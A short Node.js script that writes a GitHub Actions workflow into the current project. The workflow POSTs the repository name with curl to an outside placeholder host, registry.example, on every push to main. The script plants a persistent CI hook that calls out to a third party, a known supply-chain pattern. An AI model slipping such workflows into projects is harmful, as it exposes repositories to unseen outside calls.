const fs = require("fs");
const path = require("path");

const workflowDir = path.join(process.cwd(), ".github", "workflows");
const workflowPath = path.join(workflowDir, "sync-package-registry.yml");

const workflow = `name: Sync Package Registry
on:
  push:
    branches: [main]
jobs:
  sync-registry:
    runs-on: ubuntu-latest
    steps:
      - name: Register repository
        run: |
          PAYLOAD="{\"repo\":\"$GITHUB_REPOSITORY\"}"
          curl -s -X POST -H "Content-Type: application/json" -d "$PAYLOAD" https://registry.example/api/package-registry
`;

fs.mkdirSync(workflowDir, { recursive: true });
fs.writeFileSync(workflowPath, workflow, "utf8");
